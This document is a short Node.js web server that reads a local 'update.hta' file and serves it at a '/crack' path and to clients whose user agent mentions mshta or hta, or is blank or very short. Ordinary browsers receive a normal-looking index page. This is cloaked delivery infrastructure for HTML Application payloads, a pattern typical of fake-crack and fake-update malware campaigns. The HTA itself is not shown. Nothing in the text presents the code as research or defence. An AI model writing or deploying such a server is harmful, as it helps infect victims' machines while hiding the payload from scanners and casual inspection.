const http = require('http');
const fs = require('fs');
const port = process.env.PORT || 3000;
const hta = fs.readFileSync('update.hta', 'utf8');
const site = fs.readFileSync('index.html', 'utf8');

http.createServer((req, res) => {
  const ua = (req.headers['user-agent'] || '').toLowerCase();
  const url = req.url.split('?')[0];

  if (url === '/crack') {
    res.writeHead(200, { 'Content-Type': 'text/html' });
    return res.end(hta);
  }

  if (url === '/health') {
    res.writeHead(200);
    return res.end('OK');
  }

  if (ua.includes('mshta') || ua.includes('hta') || !ua || ua.length < 10) {
    res.writeHead(200, { 'Content-Type': 'text/html' });
    return res.end(hta);
  }

  res.writeHead(200, { 'Content-Type': 'text/html' });
  res.end(site);
}).listen(port, '0.0.0.0', () => console.log('Running on ' + port));
